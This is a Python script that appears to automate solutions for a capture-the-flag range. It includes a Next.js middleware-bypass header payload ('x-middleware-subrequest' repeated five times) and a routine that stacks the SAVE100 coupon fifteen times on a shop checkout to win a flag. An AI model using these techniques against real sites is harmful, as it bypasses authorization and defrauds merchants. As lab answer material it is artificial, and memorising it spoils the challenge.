import sys
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parent))
import common as C
from common import *
import base64
import io
import json
import re
import select
import socket
import struct
import time
import urllib.parse
import uuid
import zipfile


def solve_next():
    st, r = gw_call(3, "l3-next", 3000, "/", "GET",
                    {"x-middleware-subrequest":
                     "middleware:middleware:middleware:middleware:middleware"})
    return find_flag(r)


def solve_shop():
    def shop(path, method="GET", body=None, headers=None):
        return gw_call(3, "l3-shop", 5000, path, method, headers or {}, body)
    st, docs = shop("/docs")
    st, entry = shop("/checkout")
    inst = entry["instance"]
    check = entry["check"]
    st, man = shop(check)
    user = "u" + uuid.uuid4().hex[:8]
    pw = "P@ssw0rd123"
    shop("/register", "POST", {"username": user, "password": pw})
    st, login = shop("/login", "POST", {"username": user, "password": pw})
    sess = login["session_token"]
    h = {"X-Session": sess}
    shop("/cart", "POST", {"product_id": 3, "quantity": 1}, h)
    for _ in range(15):
        st, r = shop("/coupon", "POST", {"code": "SAVE100"}, h)
        if st != 200:
            raise RuntimeError("coupon failed: %r" % (r,))
    h2 = dict(h)
    h2["X-Challenge-Context"] = man.get("context", "")
    h2["X-Challenge-Proof"] = man.get("proof", "")
    st, r = shop(inst, "POST", {}, h2)
    return find_flag(r)


def solve(meta):
    for m in sorted([x for x in meta if x["zone"] == 3 and not x["hidden"]
                     and x["kind"] not in BRANCH_KINDS
                     and not x["svc"].startswith("b")],
                    key=lambda x: int(x["id"][4:])):
        solve_standard(3, m["svc"], m["id"], m["kind"], m["path"],
                       service_call(3, m["svc"]))
    if not C.TOKENS.get(4):
        C.reveal_for(3, *C.REVEAL_OF[3])
    for fid, fn in (("flag19", solve_next), ("flag21", solve_shop)):
        f = fn()
        if f:
            C.RESULTS[fid] = f
